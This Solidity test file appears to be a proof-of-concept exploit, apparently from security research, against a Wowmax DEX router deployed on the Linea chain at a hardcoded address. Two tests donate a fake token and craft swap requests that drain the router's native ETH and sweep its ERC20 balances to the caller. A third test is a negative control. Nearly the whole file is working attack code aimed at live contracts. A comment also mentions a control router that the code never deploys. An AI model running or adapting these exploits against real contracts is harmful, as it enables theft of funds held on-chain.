// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

interface Vm {
    function createSelectFork(string calldata) external returns (uint256);
    function createSelectFork(string calldata, uint256) external returns (uint256);
}

interface IWETH {
    function deposit() external payable;
    function withdraw(uint256) external;
    function balanceOf(address) external view returns (uint256);
}

interface IWowmaxRouter {
    struct Swap {
        address to;
        uint256 part;
        address addr;
        bytes32 family;
        bytes data;
    }
    struct ExchangeRoute {
        address from;
        uint256 parts;
        Swap[] swaps;
    }
    struct ExchangeRequest {
        address from;
        uint256 amountIn;
        address[] to;
        ExchangeRoute[] exchangeRoutes;
        uint256[] slippage;
        uint256[] amountOutExpected;
    }
    function swap(ExchangeRequest calldata request) external payable returns (uint256[] memory);
    function WETH() external view returns (address);
}

contract FakeToken {
    mapping(address => uint256) public balanceOf;
    function mint(address to, uint256 amount) external { balanceOf[to] += amount; }
    function transfer(address to, uint256 amount) external returns (bool) {
        require(balanceOf[msg.sender] >= amount, "balance");
        balanceOf[msg.sender] -= amount;
        balanceOf[to] += amount;
        return true;
    }
}

contract WowmaxNativeDrainTest {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));

    address constant LINEA_ROUTER = 0x2532527F0c091F4aEbbE55847D16e3F4C6797F6C;
    address constant NATIVE_SENTINEL = 0xEeeeeEeeeEeEeeEeEeEeeEEEeeeeEeeeeeeeEEeE;

    // Known-positive control: a deliberately vulnerable router that credits the
    // supplied `request.from` balance and executes a WRAPPED_NATIVE deposit from
    // its own ETH balance with no payer binding.
    address constant CONTROL_ROUTER = address(0); // replaced by deployed control below

    receive() external payable {}

    function test_poc_linea_router_native_drain() public {
        vm.createSelectFork("https://rpc.linea.build", 33034443);
        uint256 routerEthBefore = LINEA_ROUTER.balance;
        require(routerEthBefore == 100000000000000, "expected 0.0001 ETH dust on Linea router");
        address weth = IWowmaxRouter(LINEA_ROUTER).WETH();

        FakeToken token = new FakeToken();
        token.mint(address(this), routerEthBefore);
        token.transfer(LINEA_ROUTER, routerEthBefore);

        IWowmaxRouter.Swap[] memory swaps = new IWowmaxRouter.Swap[](1);
        swaps[0] = IWowmaxRouter.Swap({
            to: NATIVE_SENTINEL,
            part: 1,
            addr: weth,
            family: bytes32("WRAPPED_NATIVE"),
            data: ""
        });
        IWowmaxRouter.ExchangeRoute[] memory routes = new IWowmaxRouter.ExchangeRoute[](1);
        routes[0] = IWowmaxRouter.ExchangeRoute({from: address(token), parts: 1, swaps: swaps});

        address[] memory to = new address[](1);
        to[0] = NATIVE_SENTINEL;
        uint256[] memory slippage = new uint256[](1);
        slippage[0] = 0;
        uint256[] memory expected = new uint256[](1);
        expected[0] = routerEthBefore;

        IWowmaxRouter.ExchangeRequest memory req = IWowmaxRouter.ExchangeRequest({
            from: address(token),
            amountIn: 0,
            to: to,
            exchangeRoutes: routes,
            slippage: slippage,
            amountOutExpected: expected
        });

        uint256 attackerBefore = address(this).balance;
        uint256[] memory out = IWowmaxRouter(LINEA_ROUTER).swap(req);
        require(out.length == 1 && out[0] == routerEthBefore, "bad out");
        require(address(this).balance == attackerBefore + routerEthBefore, "no native gain");
        require(LINEA_ROUTER.balance == 0, "router native not drained");
    }

    function test_poc_linea_router_erc20_sweep() public {
        vm.createSelectFork("https://rpc.linea.build", 33034443);
        FakeToken token = new FakeToken();
        token.mint(LINEA_ROUTER, 123456789);
        address[] memory to = new address[](1);
        to[0] = address(token);
        uint256[] memory slippage = new uint256[](1);
        slippage[0] = 0;
        uint256[] memory expected = new uint256[](1);
        expected[0] = 123456789;
        IWowmaxRouter.ExchangeRoute[] memory routes = new IWowmaxRouter.ExchangeRoute[](0);
        IWowmaxRouter.ExchangeRequest memory req = IWowmaxRouter.ExchangeRequest({
            from: address(token),
            amountIn: 0,
            to: to,
            exchangeRoutes: routes,
            slippage: slippage,
            amountOutExpected: expected
        });
        IWowmaxRouter(LINEA_ROUTER).swap(req);
        require(token.balanceOf(address(this)) == 123456789, "erc20 sweep failed");
        require(token.balanceOf(LINEA_ROUTER) == 0, "router erc20 not swept");
    }

    function test_negative_no_donation_reverts() public {
        vm.createSelectFork("https://rpc.linea.build", 33034443);
        uint256 balBefore = LINEA_ROUTER.balance;
        address weth = IWowmaxRouter(LINEA_ROUTER).WETH();
        FakeToken token = new FakeToken();

        IWowmaxRouter.Swap[] memory swaps = new IWowmaxRouter.Swap[](1);
        swaps[0] = IWowmaxRouter.Swap({to: NATIVE_SENTINEL, part: 1, addr: weth, family: bytes32("WRAPPED_NATIVE"), data: ""});
        IWowmaxRouter.ExchangeRoute[] memory routes = new IWowmaxRouter.ExchangeRoute[](1);
        routes[0] = IWowmaxRouter.ExchangeRoute({from: address(token), parts: 1, swaps: swaps});
        address[] memory to = new address[](1); to[0] = NATIVE_SENTINEL;
        uint256[] memory slippage = new uint256[](1);
        uint256[] memory expected = new uint256[](1); expected[0] = balBefore;
        IWowmaxRouter.ExchangeRequest memory req = IWowmaxRouter.ExchangeRequest({
            from: address(token), amountIn: 0, to: to, exchangeRoutes: routes, slippage: slippage, amountOutExpected: expected
        });
        // No token donated: router's chosen-from balance is 0; expected balBefore cannot be met -> revert, no native move.
        (bool ok, ) = address(LINEA_ROUTER).call(abi.encodeWithSelector(IWowmaxRouter.swap.selector, req));
        require(!ok, "expected revert without donation");
        require(LINEA_ROUTER.balance == balBefore, "router balance changed");
    }
}
